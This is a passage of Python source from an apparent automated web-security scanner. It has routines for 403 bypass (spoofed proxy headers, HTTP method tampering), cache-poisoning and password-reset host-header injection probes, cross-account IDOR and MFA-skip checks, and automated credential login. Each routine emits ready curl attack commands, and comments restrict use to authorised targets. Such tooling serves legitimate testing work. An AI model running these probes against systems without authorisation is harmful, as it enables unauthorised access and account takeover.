# Multi-header combos — the origin often trusts a *pair* (IP + proto, or an
# edge-rewrite header pointing the request back at the protected path).
HEADER_BYPASS_COMBOS = [
    {"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Proto": "http"},
    {"X-Original-URL": "/", "X-Forwarded-For": "127.0.0.1"},
    {"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Host": "localhost"},
    {"True-Client-IP": "127.0.0.1", "X-Forwarded-For": "127.0.0.1"},
]

# HTTP method tampering — an ACL that only guards GET often leaves POST/PUT/
# PATCH/TRACE/OPTIONS (or an unknown verb many frameworks route like GET) open.
METHOD_BYPASS = ["POST", "PUT", "PATCH", "DELETE", "OPTIONS", "HEAD", "TRACE", "CONNECT", "FOO",
                 # WebDAV verbs — frameworks often route these to GET logic while the
                 # ACL only guards GET/POST (per 2025 403-bypass write-ups + HackTricks).
                 "PROPFIND", "MOVE", "COPY", "MKCOL", "LOCK"]

# Status codes that, when they REPLACE a 401/403 baseline, mean a different
# (often less-protected) code path was reached. REDIRECTS (301/302/303/307/308) are
# deliberately NOT here: a 403→3xx is overwhelmingly just path normalisation (e.g.
# a "%2f" suffix redirecting to the trailing-slash form) and flooded reports with
# bogus "ACL bypass" Mediums. 200/201 get the stronger content-based check in the
# strong-hit branch, so they are not treated as a status-change tell either. What
# remains is genuinely interesting: 405 = route exists behind the ACL but rejects the
# verb; 5xx = the request reached real server-side logic.
BYPASS_STATUS_CHANGE = {405, 500, 501, 502}

# Verbs that a CDN/web-server rejects with a blanket 405 regardless of the path
# or its ACL: TRACE/CONNECT are method-blocked at the edge (Cloudflare answers
# 405 for TRACE on EVERY path), and OPTIONS/HEAD/unknown verbs likewise get a
# uniform 405. A 403→405 on these is NOT an access-control signal — it was never
# an ACL decision — so it only flooded reports (≈40 bogus "ACL lead" lines on a
# single Cloudflare host). For these verbs we require a 5xx (the request actually
# reached server-side logic); 405 alone is dropped. Routable verbs
# (POST/PUT/PATCH/DELETE + WebDAV) keep the 405 tell, where it genuinely means
# "the route exists behind the ACL but rejects this verb".
NONROUTABLE_PROBE_VERBS = {"TRACE", "CONNECT", "OPTIONS", "HEAD", "FOO"}


def _status_change_bypass(base_status: int, variant_status: int, method: str = "GET") -> bool:
    """True if a 401/403 baseline turned into a materially different status.

    This is the manual-tester heuristic: with Burp you note that the blocked
    403 becomes a 405 (method reached the route but verb rejected → route exists
    behind the ACL) or a 500 (payload hit real server-side code). Each is worth a
    hand check — not proof on its own. A 403→405 on an edge-blocked verb
    (TRACE/CONNECT/OPTIONS/HEAD/unknown) is noise and is rejected here.
    """
    if base_status not in (401, 403):
        return False
    if variant_status == base_status:
        return False
    if variant_status not in BYPASS_STATUS_CHANGE:
        return False
    if variant_status == 405 and method.upper() in NONROUTABLE_PROBE_VERBS:
        return False                       # blanket edge 405 — not an ACL lead
    return True


def is_cleartext_downgrade(target_url: str, location: str) -> bool:
    """True if an https target redirects to a cleartext http:// Location."""
    if not target_url.lower().startswith("https://") or not location:
        return False
    loc = location.strip().lower()
    # Protocol-relative (//host) keeps the scheme → not a downgrade.
    return loc.startswith("http://")


# Body markers that mean the "200" is really still an access-denied/error page
# (CDNs and origins often serve a 200 "Forbidden"/challenge page).
ACCESS_DENIED_MARKERS = (
    "403 forbidden", "401 unauthorized", "access denied", "not authorized",
    "forbidden", "attention required", "you have been blocked", "request blocked",
    "error 403", "error 401", "permission denied", "sign in", "log in to continue",
    # WAF / block pages that return HTTP 200 with a rejection body
    "request rejected", "requested url was rejected", "consult with your administrator",
    "support id", "web application firewall", "incident id", "your request has been blocked",
    "blocked by", "unauthorized access", "not acceptable",
)


def looks_like_access_denied(body_text: str) -> bool:
    """True if a body (even a 200) is really a forbidden/login/challenge page."""
    t = (body_text or "")[:2000].lower()
    return any(m in t for m in ACCESS_DENIED_MARKERS)


def _candidate_bypass(status: int, body: bytes, base_body: bytes) -> bool:
    """A 200 only counts as a possible bypass if it is real, distinct content."""
    if status not in (200, 201):
        return False
    if not body or len(body) <= 150:          # tiny stub / empty = not real access
        return False
    if base_body is not None and body == base_body:  # identical to the denied page
        return False
    if looks_like_access_denied(body.decode("utf-8", "replace")):
        return False
    return True


def _hdr_curl(url: str, hdrs: dict = None, method: str = "GET") -> str:
    """Build a copy-paste curl one-liner for a bypass variant."""
    parts = []
    if method != "GET":
        parts.append(f"-X {method}")
    for k, v in (hdrs or {}).items():
        parts.append(f'-H "{k}: {v}"')
    extra = (" " + " ".join(parts)) if parts else ""
    return f'curl -sk -o /dev/null -w "%{{http_code}} %{{size_download}}\\n"{extra} "{url}"'


def detect_access_control_bypass(url: str) -> list:
    """If `url` is 401/403, hunt for a bypass via path-norm, trusted-proxy
    header spoofs/combos, and HTTP method tampering.

    Two classes of signal, both re-confirmed on a second request so transient
    edge noise and unstable boundaries drop out:

      • STRONG  — a variant returns 200/201 with distinct, non-error content
                  (High: reportable access to protected content).
      • CHANGE  — a 403/401 that becomes 302/301/307/405/500/… (Medium: the
                  "403→302" tell that a different, often less-protected, code
                  path was reached — needs a manual Burp follow-up to prove).

    Emits copy-paste curl + ffuf one-liners for each candidate.
    """
    findings = []
    try:
        base_status, _, base_body = http_get(url, follow=False)
    except Exception:
        return findings
    if base_status not in (401, 403):
        return findings

    from urllib.parse import urlsplit
    parts = urlsplit(url)
    origin = f"{parts.scheme}://{parts.netloc}"
    path = parts.path or "/"

    def _confirmed(variant_url: str, headers=None, method: str = "GET") -> tuple:
        """200-content bypass: request once, re-confirm stable. Returns (ok, body)."""
        try:
            st, _, body = http_get(variant_url, headers=headers, method=method, follow=False)
        except Exception:
            return (False, b"")
        if not _candidate_bypass(st, body, base_body):
            return (False, b"")
        try:
            b2, _, _ = http_get(url, follow=False)
            v2s, _, v2b = http_get(variant_url, headers=headers, method=method, follow=False)
        except Exception:
            return (False, b"")
        if b2 not in (401, 403):
            return (False, b"")
        if not _candidate_bypass(v2s, v2b, base_body):
            return (False, b"")
        return (True, v2b)

    def _confirmed_change(variant_url: str, headers=None, method: str = "GET") -> tuple:
        """Status-change bypass (403→3xx/405/5xx). Re-confirms twice. Returns (ok, status)."""
        try:
            st, _, _ = http_get(variant_url, headers=headers, method=method, follow=False)
        except Exception:
            return (False, 0)
        if not _status_change_bypass(base_status, st, method):
            return (False, 0)
        try:
            b2, _, _ = http_get(url, follow=False)
            v2s, _, _ = http_get(variant_url, headers=headers, method=method, follow=False)
        except Exception:
            return (False, 0)
        if b2 not in (401, 403):
            return (False, 0)                         # boundary not stable
        if not _status_change_bypass(base_status, v2s, method):
            return (False, 0)                         # not reproducible
        return (True, v2s)

    strong_hit = False       # cap: one strong finding per URL keeps the report clean
    change_hit = False

    # 1) path-normalisation variants ─────────────────────────────────────────
    for vp in path_bypass_variants(path):
        vu = origin + vp
        if not strong_hit:
            ok, body = _confirmed(vu)
            if ok:
                strong_hit = True
                findings.append({"severity": "High", "category": "access-bypass",
                    "title": "Access-control bypass via path normalisation (200 content)",
                    "url": vu,
                    "detail": f"Baseline {url} = HTTP {base_status}; variant = HTTP 200 "
                              f"({len(body)} bytes of distinct content, confirmed twice). "
                              "Edge/WAF path ACL bypassed — protected content served.",
                    "command": _hdr_curl(vu),
                    "command2": f'ffuf -w /dev/null -u "{vu}" -mc all   # compare to baseline {base_status}',
                    "remediation": "Normalise the path BEFORE the ACL check; match edge and origin parsers."})
                continue
        if not change_hit:
            ok, st = _confirmed_change(vu)
            if ok:
                change_hit = True
                findings.append({"severity": "Low", "category": "access-bypass",
                    "title": f"ACL lead via path normalisation ({base_status}→{st})",
                    "url": vu,
                    "detail": f"Baseline {url} = HTTP {base_status}; variant = HTTP {st} "
                              "(confirmed twice). A 405 means the route exists behind the ACL but "
                              "rejects the verb; a 5xx means the request reached real server-side "
                              "logic. This is a LEAD, not a bypass — inspect the body in Burp to "
                              "confirm whether protected content is actually served.",
                    "command": _hdr_curl(vu),
                    "command2": f'curl -sik "{vu}"   # inspect Location / body after the status flip',
                    "remediation": "Normalise the path BEFORE the ACL check; match edge and origin parsers."})

    # 2) trusted-proxy header spoofs + combos ────────────────────────────────
    for hdrs in HEADER_BYPASS_SETS + HEADER_BYPASS_EXTRA + HEADER_BYPASS_COMBOS:
        label = ", ".join(f"{k}: {v}" for k, v in hdrs.items())
        if not strong_hit:
            ok, body = _confirmed(url, headers=hdrs)
            if ok:
                strong_hit = True
                findings.append({"severity": "High", "category": "access-bypass",
                    "title": "Access-control bypass via trusted-proxy header spoof (200 content)",
                    "url": url,
                    "detail": f"Baseline HTTP {base_status}; with [{label}] = HTTP 200 "
                              f"({len(body)} bytes of distinct content, confirmed twice). "
                              "Origin trusts a client-supplied proxy header.",
                    "command": _hdr_curl(url, hdrs),
                    "remediation": "Never trust X-Forwarded-*/X-Original-URL/Forwarded from clients; strip them at the edge."})
                continue
        if not change_hit:
            ok, st = _confirmed_change(url, headers=hdrs)
            if ok:
                change_hit = True
                findings.append({"severity": "Low", "category": "access-bypass",
                    "title": f"ACL lead via header spoof ({base_status}→{st})",
                    "url": url,
                    "detail": f"Baseline HTTP {base_status}; with [{label}] = HTTP {st} "
                              "(confirmed twice). Origin reacts to a client-supplied proxy header "
                              "(405 = verb rejected on an existing route; 5xx = backend reached). "
                              "This is a LEAD, not a bypass — confirm protected content is served.",
                    "command": _hdr_curl(url, hdrs),
                    "remediation": "Never trust X-Forwarded-*/X-Original-URL/Forwarded from clients; strip them at the edge."})

    # 3) HTTP method tampering ────────────────────────────────────────────────
    for m in METHOD_BYPASS:
        if not strong_hit:
            ok, body = _confirmed(url, method=m)
            if ok:
                strong_hit = True
                findings.append({"severity": "High", "category": "access-bypass",
                    "title": f"Access-control bypass via HTTP method tampering ({m})",
                    "url": url,
                    "detail": f"GET {url} = HTTP {base_status}; {m} = HTTP 200 "
                              f"({len(body)} bytes of distinct content, confirmed twice). "
                              "The ACL only guards GET.",
                    "command": _hdr_curl(url, method=m),
                    "remediation": "Apply the authorization check to ALL methods, not just GET; deny unknown verbs."})
                continue
        if not change_hit:
            ok, st = _confirmed_change(url, method=m)
            if ok:
                change_hit = True
                findings.append({"severity": "Low", "category": "access-bypass",
                    "title": f"ACL lead via method tampering ({m}: {base_status}→{st})",
                    "url": url,
                    "detail": f"GET = HTTP {base_status}; {m} = HTTP {st} (confirmed twice). "
                              f"A 405 means the route exists behind the ACL but rejects {m}; "
                              "a 5xx means the verb reached real server-side logic. This is a LEAD, "
                              "not a bypass — confirm whether protected content is actually served.",
                    "command": _hdr_curl(url, method=m),
                    "remediation": "Apply the authorization check to ALL methods, not just GET; deny unknown verbs."})
        if strong_hit and change_hit:
            break
    return findings


def detect_tls_downgrade(url: str) -> list:
    """Flag an https endpoint that 3xx-redirects to cleartext http://."""
    findings = []
    if not url.lower().startswith("https://"):
        return findings
    try:
        status, hdrs, _ = http_get(url, follow=False)
    except Exception:
        return findings
    location = hdrs.get("location") or hdrs.get("Location") or ""
    if 300 <= status < 400 and is_cleartext_downgrade(url, location):
        findings.append({"severity": "Medium", "category": "tls-downgrade",
            "title": "HTTPS endpoint redirects to cleartext HTTP",
            "url": url,
            "detail": f"HTTP {status} → Location: {location}. Traffic is downgraded to http:// "
                      "(MITM / cookie-leak exposure before HSTS can apply).",
            "command": f'curl -skI "{url}" | grep -i "^location"',
            "remediation": "Redirect only to https:// and send HSTS with includeSubDomains + preload."})
    return findings


def detect_cache_poisoning(base_url: str) -> list:
    """Probe for unkeyed-header reflection (classic web-cache-poisoning primitive).

    A random cache-buster query string is added so OUR probe keys to a unique
    URL and cannot poison the cache entry real users receive. We only report a
    High when the injected value reflects AND the response looks cacheable."""
    findings = []
    marker = "cachepoison.example.com"
    cb = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
    probe_url = base_url + ("&" if "?" in base_url else "?") + f"cb={cb}"
    try:
        for hdr, val in CACHE_POISON_HEADERS:
            try:
                st, h, b = http_get(probe_url, headers={hdr: val}, timeout=8)
            except Exception:
                continue
            h = norm_headers(h)
            body_head = b[:6000].decode("utf-8", "replace")
            mark = marker if hdr != "X-Forwarded-Scheme" else "nothttps"
            if mark in body_head or mark in h.get("location", ""):
                xcache = h.get("x-cache", "").lower()
                cacheable = bool(h.get("age") or "public" in h.get("cache-control", "").lower()
                                 or "hit" in xcache or "miss" in xcache)
                sev = "High" if cacheable else "Low"
                findings.append({
                    "severity": sev, "category": "cache-poison",
                    "title": f"Host/scheme override reflected via {hdr}"
                             + (" (response cacheable)" if cacheable else " (no cache signal)"),
                    "url": base_url,
                    "evidence": (f"Injected {hdr}: {val} → reflected in response. "
                                 f"Cache signals: X-Cache='{h.get('x-cache','')}' Age='{h.get('age','')}' "
                                 f"Cache-Control='{h.get('cache-control','')[:60]}'"),
                    "command": f'curl -si -H "{hdr}: {val}" "{base_url}"',
                    "remediation": ("Do not reflect Host / X-Forwarded-Host into HTML or absolute URLs; "
                                    "strip these headers at the edge or exclude them from the cache key."),
                })
    except Exception:
        pass
    return findings

# ── NEW (v4.0): retire.js-lite — outdated front-end library detection ─────────
JS_LIB_VERSION_PATTERNS = {
    "jQuery":    (r'jquery[.\-/]?v?(\d+\.\d+\.\d+)', "3.5.0",
                  "DOM XSS via htmlPrefilter (CVE-2020-11022/11023), fixed in 3.5.0"),
    "lodash":    (r'lodash[.\-/]?v?(\d+\.\d+\.\d+)', "4.17.21",
                  "Prototype pollution (CVE-2020-8203 / 2021-23337), fixed in 4.17.21"),
    "AngularJS": (r'angular[.\-/]?v?(1\.\d+\.\d+)', "1.8.3",
                  "Legacy AngularJS 1.x — repeated sandbox-escape XSS; migrate off 1.x"),
    "Bootstrap": (r'bootstrap[.\-/]?v?(\d+\.\d+\.\d+)', "4.3.1",
                  "XSS in data-target / tooltips (CVE-2019-8331), fixed in 4.3.1 / 3.4.1"),
    "Moment.js": (r'moment[.\-/]?v?(\d+\.\d+\.\d+)', "2.29.4",
                  "ReDoS / path traversal (CVE-2022-24785 / 2022-31129), fixed in 2.29.4"),
}

def _ver_tuple(v: str):
    return tuple(int(x) for x in v.split(".")[:3])

def detect_js_lib_versions(base_url: str, extra_text: str = "") -> list:
    findings, seen = [], set()
    text = extra_text
    try:
        _, _, body = http_get(base_url, timeout=8)
        text = body.decode("utf-8", "replace") + " " + extra_text
    except Exception:
        pass
    for lib, (pat, fixed, note) in JS_LIB_VERSION_PATTERNS.items():
        m = re.search(pat, text, re.I)
        if not m:
            continue
        ver = m.group(1)
        if lib in seen:
            continue
        try:
            outdated = _ver_tuple(ver) < _ver_tuple(fixed)
        except Exception:
            continue
        if outdated:
            seen.add(lib)
            findings.append({
                "severity": "Medium", "category": "outdated-lib",
                "title": f"Outdated {lib} {ver} (< {fixed})", "url": base_url,
                "evidence": f"{lib} {ver} detected — {note}",
                "command": f'curl -s "{base_url}" | grep -iEo "{lib.lower()}[.\\-/]?v?[0-9.]+"',
                "remediation": f"Upgrade {lib} to >= {fixed}.",
            })
    return findings

# ══════════════════════════════════════════════════════════════════════════════
#  v5.9 — AUTO-MANUAL: run the by-hand playbook instead of only printing it
# ══════════════════════════════════════════════════════════════════════════════
# `--manual` emits a bash checklist; `--auto-manual` EXECUTES it. Every probe that
# needs no credentials is fanned out across the WHOLE discovered surface (every
# endpoint + mined param, not the scan_urls[:3] cap), and each one self-confirms:
#   • reflection/redirect/CORS/SSTI detectors already prove themselves by echo;
#   • blind SQLi/SSRF/XXE/RCE route through the managed interactsh session, so the
#     end-of-scan poll promotes them to CONFIRMED or DROPS them — never a lead.
# The auth-bound recipes that structurally need accounts — cross-account IDOR/BOLA,
# MFA/step-up skip, password-reset host-header injection — run ONLY when you supply
# your OWN test-account credentials, and each is proven, not asserted:
#   • IDOR: an object seen under account B, then read byte-for-byte by account A.
#   • MFA-skip: a pre-2FA token (you captured it) reaching post-auth data.
#   • reset host injection: an OOB callback keyed to the spoofed Host actually fires.
# Authorised targets, your own accounts, only.

_AM_UUID_RE = re.compile(r'"(?:id|user_?id|account_?id|order_?id|invoice_?id|doc_?id|uuid|_id)"\s*:\s*"([0-9a-zA-Z][0-9a-zA-Z._-]{5,})"')
_AM_NUM_RE  = re.compile(r'"(?:id|user_?id|account_?id|order_?id|invoice_?id)"\s*:\s*(\d{2,})')
_AM_COLL_RE = re.compile(r"/(users?|accounts?|orders?|invoices?|docs?|documents?|tickets?|messages?|notifications?|projects?|files?|teams?|members?)(/|$|\?)", re.I)
_AM_SENS_RE = re.compile(r"(settings?|billing|payment|api[-_]?keys?|tokens?|admin|account|credential|password|mfa|2fa|security)", re.I)


def auth_headers(cred: str) -> dict:
    """Interpret a user-supplied credential string into request headers.

      'cookie: a=b; c=d'   → Cookie header (everything after the colon)
      'X-Name: value'      → that literal header
      'Bearer eyJ…'        → Authorization: Bearer …
      'a=b; c=d'           → Cookie header (has '=' and ';')
      bare token           → Authorization: Bearer <token>
    """
    if not cred:
        return {}
    c = cred.strip()
    low = c.lower()
    if low.startswith("cookie:"):
        return {"Cookie": c.split(":", 1)[1].strip()}
    if low.startswith("bearer "):
        return {"Authorization": c}
    head = c.split(":", 1)[0]
    if ":" in c and " " not in head and "=" not in head and "." not in head:
        name, val = c.split(":", 1)
        return {name.strip(): val.strip()}
    if "=" in c and ";" in c:
        return {"Cookie": c}
    return {"Authorization": f"Bearer {c}"}


def _am_resolve(u: str, base_url: str) -> str:
    """Resolve a possibly-relative discovered endpoint against the scanned host."""
    if u.startswith("http"):
        return u
    from urllib.parse import urljoin
    return urljoin(base_url.rstrip("/") + "/", u.lstrip("/"))


def _am_owned_ids(list_url: str, hdr: dict) -> list:
    """GET a collection as its owner and pull object identifiers out of the JSON."""
    try:
        st, _, b = http_get(list_url, headers=hdr, timeout=10)
    except Exception:
        return []
    if st not in (200, 201):
        return []
    text = b.decode("utf-8", "replace")
    if looks_like_access_denied(text):
        return []
    ids = _AM_UUID_RE.findall(text) + _AM_NUM_RE.findall(text)
    # stable-unique, drop trivially-short numerics that are usually counts/flags
    return [i for i in dict.fromkeys(ids) if not (i.isdigit() and len(i) < 2)][:6]


def _am_bodies_match(a: str, b: str) -> bool:
    """True when two response bodies represent the SAME object (not merely both
    200). Exact match, or the owner's payload is substantively contained in the
    attacker's — strong enough to rule out 'API ignores the id and returns /me'."""
    a, b = (a or "").strip(), (b or "").strip()
    if not a or not b:
        return False
    if a == b:
        return True
    core = a[:400]
    return len(core) >= 80 and core in b


def idor_cross_account(result: "ScanResult", base_url: str,
                       hdr_a: dict, hdr_b: dict) -> list:
    """Cross-account BOLA/IDOR, proven with two of YOUR OWN accounts.

    For each collection endpoint: list it as the owner, take an object id the
    owner genuinely holds, then try to read that exact object as the OTHER tenant
    (and with no credentials at all). A CONFIRMED finding only when a different
    identity reads the owner's bytes — so an API that returns the caller's own
    record regardless of id can never false-positive here."""
    findings = []
    coll = ["/api/me", "/api/account", "/api/users", "/api/users/me", "/api/orders",
            "/api/invoices", "/api/documents", "/api/v1/users", "/api/v1/orders",
            "/api/notifications", "/api/preferences", "/api/memory", "/api/memory/learned"]
    for u in (result.endpoints or []):
        ru = _am_resolve(u, base_url)
        if _AM_COLL_RE.search(ru):
            coll.append(ru.split("?")[0])
    coll = list(dict.fromkeys(_am_resolve(c, base_url) for c in coll))[:25]

    directions = []
    if hdr_b and hdr_a:
        directions.append((hdr_b, hdr_a, "B", "A"))
    if hdr_a and hdr_b:
        directions.append((hdr_a, hdr_b, "A", "B"))

    seen_obj = set()
    for owner_hdr, atk_hdr, owner, atk in directions:
        for cu in coll:
            base_coll = cu.split("?")[0].rstrip("/")
            for oid in _am_owned_ids(cu, owner_hdr):
                obj_url = f"{base_coll}/{oid}"
                if obj_url in seen_obj:
                    continue
                seen_obj.add(obj_url)
                try:
                    st_o, _, b_o = http_get(obj_url, headers=owner_hdr, timeout=10)
                    st_x, _, b_x = http_get(obj_url, headers=atk_hdr,  timeout=10)
                    st_n, _, b_n = http_get(obj_url, timeout=10)
                except Exception:
                    continue
                if st_o not in (200, 201):
                    continue                      # not a real object URL for the owner
                body_o = b_o.decode("utf-8", "replace")
                if looks_like_access_denied(body_o):
                    continue
                # (1) another tenant reads the owner's exact object → cross-account BOLA
                if st_x in (200, 201):
                    body_x = b_x.decode("utf-8", "replace")
                    if str(oid) in body_x and _am_bodies_match(body_o, body_x):
                        findings.append({
                            "severity": "High", "category": "idor",
                            "title": f"CONFIRMED cross-account IDOR/BOLA at {base_coll}/{{id}}",
                            "url": obj_url,
                            "evidence": (f"Object {oid} belongs to account {owner} (listed under {owner}'s own "
                                         f"token) yet account {atk} reads the identical record "
                                         f"({len(body_o)} B, byte-matched). Different identity, same private data."),
                            "command": (f'# proof — same object, two identities:\n'
                                        f'curl -si "{obj_url}" -H "Authorization: Bearer <TOKEN_{owner}>"   # owner\n'
                                        f'curl -si "{obj_url}" -H "Authorization: Bearer <TOKEN_{atk}>"   # attacker → same data = IDOR'),
                            "remediation": "Enforce object-level authorization (OWASP API1): bind every object to its "
                                           "owner and check the caller owns it before returning it. Caveat: confirm the "
                                           "object is account-scoped, not a deliberately shared/public resource.",
                        })
                        continue
                # (2) the owner's object is readable with NO credentials → missing authZ
                if st_n in (200, 201):
                    body_n = b_n.decode("utf-8", "replace")
                    if str(oid) in body_n and _am_bodies_match(body_o, body_n):
                        findings.append({
                            "severity": "High", "category": "idor",
                            "title": f"CONFIRMED missing object-level auth (unauthenticated) at {base_coll}/{{id}}",
                            "url": obj_url,
                            "evidence": (f"Object {oid} ({owner}'s record) is returned with NO Authorization header "
                                         f"at all — {len(body_o)} B, byte-matched to the authenticated response."),
                            "command": f'curl -si "{obj_url}"   # no token, still returns the object',
                            "remediation": "Require authentication AND object-level authorization on every object route.",
                        })
    return findings


def auth_workflow_probe(result: "ScanResult", base_url: str, hdr_premfa: dict) -> list:
    """MFA / step-up skip. You pass a token captured AFTER password but BEFORE the
    second factor (--auth-a-pre-mfa). If that half-authenticated session already
    reaches post-auth data, the 2nd factor is not enforced server-side — the whole
    MFA step is client-side theatre. CONFIRMED because the token's stage is known."""
    if not hdr_premfa:
        return []
    sens = ["/api/account", "/api/preferences", "/api/user/settings", "/api/billing",
            "/api/payment-methods", "/api/apikeys", "/api/tokens", "/api/me",
            "/api/memory", "/api/allowance", "/dashboard", "/settings",
            "/api/notifications", "/api/models/enabled"]
    for u in (result.endpoints or []):
        ru = _am_resolve(u, base_url)
        if _AM_SENS_RE.search(ru):
            sens.append(ru.split("?")[0])
    sens = list(dict.fromkeys(_am_resolve(s, base_url) for s in sens))[:30]

    reached = []
    for u in sens:
        try:
            st, _, b = http_get(u, headers=hdr_premfa, timeout=10)
        except Exception:
            continue
        txt = b.decode("utf-8", "replace")
        if st in (200, 201) and len(b) > 80 and not looks_like_access_denied(txt):
            reached.append(f"{u} ({st}, {len(b)} B)")
    if not reached:
        return []
    return [{
        "severity": "High", "category": "auth-bypass",
        "title": "CONFIRMED MFA / step-up bypass — pre-2FA session reaches post-auth data",
        "url": reached[0].split(" ")[0],
        "evidence": ("A session token captured BEFORE the second factor completed already returns "
                     f"authenticated data from {len(reached)} endpoint(s): " + "; ".join(reached[:6])),
        "command": 'curl -si "' + reached[0].split(" ")[0] + '" -H "Authorization: Bearer <PRE_MFA_TOKEN>"',
        "remediation": "Enforce the second factor server-side: a pre-2FA session must be rejected by every "
                       "protected route until the factor is verified, not merely hidden in the UI.",
    }]


def reset_host_injection(base_url: str, reset_email: str) -> list:
    """Password-reset host-header poisoning, OOB-proven. Sends a reset for YOUR
    test inbox with the Host / X-Forwarded-Host spoofed to a managed interactsh
    label; if the reset link is built from that header the callback fires and the
    end-of-scan poll confirms it. No OOB session or no --reset-email → no probe
    (we never emit an unprovable lead)."""
    sess = OOB_SESSION
    if sess is None or not getattr(sess, "started", False) or not reset_email:
        return []
    reset_eps = ["/api/auth/forgot-password", "/api/password/reset", "/api/forgot-password",
                 "/password/forgot", "/api/auth/reset", "/forgot-password",
                 "/api/user/reset-password", "/api/auth/password/reset"]
    out = []
    for ep in reset_eps:
        url = base_url.rstrip("/") + ep
        cb, marker = sess.payload("resethost", {"module": "host-header", "url": url})
        host = cb.split("://", 1)[1]
        body = json.dumps({"email": reset_email})
        for hdr in ({"Host": host}, {"X-Forwarded-Host": host}, {"Host": host, "X-Forwarded-Host": host}):
            try:
                http_get(url, headers={**hdr, "Content-Type": "application/json"},
                         method="POST", body=body, timeout=10)
            except Exception:
                pass
        out.append({
            "severity": "Info", "category": "host-header",
            "title": f"Password-reset host-injection probe SENT at {ep} — awaiting OOB",
            "url": url,
            "_oob_marker": marker, "_oob_class": "Host-Header Injection (password-reset)",
            "detail": (f"POSTed a reset for {reset_email} with Host/X-Forwarded-Host set to a managed "
                       "callback. If the reset link is built from that header, loading it fires the "
                       "callback and this auto-confirms; nothing fires → dropped. A confirmed hit means "
                       "the reset token can be delivered to an attacker-controlled host (→ ATO)."),
            "command": f'curl -si "{url}" -H "Host: {host}" -H "Content-Type: application/json" -d \'{{"email":"{reset_email}"}}\'',
            "remediation": "Build reset links from a server-side canonical base URL; never trust Host / "
                           "X-Forwarded-Host. Scope reset tokens and expire them fast.",
        })
    return out


def _split_creds(s: str):
    """'user:pass' → (user, pass). Password may contain ':'. '' → (None, None)."""
    if not s or ":" not in s:
        return (None, None)
    u, p = s.split(":", 1)
    return (u.strip(), p)


def _cookie_header_from_pairs(pairs: dict) -> str:
    return "; ".join(f"{k}={v}" for k, v in pairs.items() if v)


def _token_from_json(text: str):
    """Pull a bearer-style token out of a JSON login response, if present."""
    try:
        obj = json.loads(text)
    except Exception:
        return ""
    if not isinstance(obj, dict):
        return ""
    # look through a couple of common nestings
    pools = [obj, obj.get("data") or {}, obj.get("result") or {}, obj.get("session") or {}]
    for d in pools:
        if not isinstance(d, dict):
            continue
        for k in ("access_token", "accessToken", "token", "jwt", "id_token",
                  "idToken", "authToken", "api_token"):
            v = d.get(k)
            if isinstance(v, str) and len(v) >= 10:
                return v
    return ""


def verify_session(cred_str: str, check_urls: list) -> bool:
    """A captured credential is only usable if it actually reads authenticated
    data. GET each candidate endpoint with it; success = 2xx that isn't a login /
    access-denied page. This is what stops a dead login silently turning every
    IDOR probe into a false 'not vulnerable'."""
    hdr = auth_headers(cred_str)
    if not hdr:
        return False
    for u in check_urls:
        if not u:
            continue
        try:
            st, _, b = http_get(u, headers=hdr, timeout=10)
        except Exception:
            continue
        if st in (200, 201) and not looks_like_access_denied(b.decode("utf-8", "replace")):
            return True
    return False


def auto_login_http(login_url: str, user: str, pw: str, login_api: str = "") -> tuple:
    """Log in over plain HTTP (no browser). Returns (cred_str, pre_mfa_cred_str).

    Collects cookies + CSRF from the login page, then POSTs credentials — NextAuth
    credential flow first when detected, then JSON, then form-encoded — and keeps
    whatever Set-Cookie / token the server hands back. pre_mfa is set only when the
    login response signals an MFA challenge rather than a finished session."""
    from urllib.parse import urlsplit, urljoin
    jar, csrf = {}, ""
    base = f"{urlsplit(login_url).scheme}://{urlsplit(login_url).netloc}"

    def _absorb(hdrs):
        for sc in (hdrs or {}).get("set-cookie", "").split("\n"):
            if "=" in sc:
                nv = sc.split(";", 1)[0].strip()
                k, _, v = nv.partition("=")
                if k:
                    jar[k.strip()] = v.strip()

    # 1) prime cookies + CSRF
    try:
        st, h, b = http_get(login_url, timeout=10)
        _absorb(h)
        m = re.search(r'name=["\'](?:_?csrf(?:_?token)?|csrfmiddlewaretoken|authenticity_token)["\'][^>]*value=["\']([^"\']+)', b.decode("utf-8", "replace"), re.I)
        if m:
            csrf = m.group(1)
    except Exception:
        pass
    # NextAuth exposes CSRF at /api/auth/csrf
    if not csrf:
        try:
            st, h, b = http_get(urljoin(base, "/api/auth/csrf"), timeout=8)
            _absorb(h)
            csrf = (json.loads(b.decode("utf-8", "replace")) or {}).get("csrfToken", "") if st == 200 else ""
        except Exception:
            pass

    def _cookie_hdr():
        return {"Cookie": _cookie_header_from_pairs(jar)} if jar else {}

    # 2) candidate POST endpoints + payloads
    endpoints = [e for e in (login_api, login_url,
                             urljoin(base, "/api/auth/callback/credentials"),
                             urljoin(base, "/api/login"),
                             urljoin(base, "/api/auth/login")) if e]
    cred_str, pre_mfa = "", ""
    for ep in dict.fromkeys(endpoints):
        bodies = [
            ("application/json", json.dumps({"email": user, "username": user,
                                             "password": pw, **({"csrfToken": csrf} if csrf else {})})),
            ("application/x-www-form-urlencoded",
             "&".join(f"{k}={v}" for k, v in {"email": user, "username": user,
                      "password": pw, **({"csrfToken": csrf} if csrf else {})}.items())),
        ]
        for ctype, body in bodies:
            try:
                st, h, b = http_get(ep, headers={**_cookie_hdr(), "Content-Type": ctype},
                                    method="POST", body=body, follow=False, timeout=12)
            except Exception:
                continue
            _absorb(h)
            text = b.decode("utf-8", "replace")
            tok = _token_from_json(text)
            # MFA challenge? (interim state, not a finished session). No \b anchors —
            # real responses say "mfa_required" / "mfaRequired" where \b would miss.
            if re.search(r'(mfa|otp|2fa|two[\s_-]?factor|one[\s_-]?time|verif(?:y|ication)|challenge|step[\s_-]?up)',
                         text, re.I) and st in (200, 401, 403):
                if tok:
                    pre_mfa = f"Bearer {tok}"
                elif jar:
                    pre_mfa = f"Cookie: {_cookie_header_from_pairs(jar)}"
            if tok:
                cred_str = f"Bearer {tok}"
            elif jar:
                cred_str = f"Cookie: {_cookie_header_from_pairs(jar)}"
            if cred_str:
                return (cred_str, pre_mfa)
    if jar:
        cred_str = f"Cookie: {_cookie_header_from_pairs(jar)}"
    return (cred_str, pre_mfa)


def auto_login_browser(login_url: str, user: str, pw: str) -> tuple:
    """Log in by driving a real headless browser (handles SPA / JS logins).
    Returns (cred_str, pre_mfa_cred_str). pre_mfa is captured ONLY when an OTP/MFA
    field appears after the password step — so it genuinely is a pre-2FA session."""
    if not HAS_PLAYWRIGHT:
